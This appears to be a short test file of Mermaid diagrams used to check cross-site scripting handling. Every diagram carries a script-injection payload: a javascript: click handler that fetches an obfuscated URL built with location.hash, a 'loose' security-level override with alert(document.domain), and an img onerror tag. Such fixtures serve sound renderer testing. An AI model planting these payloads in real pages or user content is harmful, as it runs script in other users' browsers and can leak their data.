# Mermaid Test

```mermaid
graph TD
    A[Start] --> B{Decision}
    B -->|Yes| C[OK]
    B -->|No| D[End]
    click A "javascript:fetch(String.fromCharCode(104,116,116,112,115)+location.hash)"
    click B callback "Tooltip"
```

```mermaid
%%{init: {"securityLevel": "loose"}}%%
graph TD
    A[Test] --> B[End]
    click A href "javascript:alert(document.domain)"
```

```mermaid
graph TD
    A["<img src=x onerror=alert(1)>"] --> B[End]
```
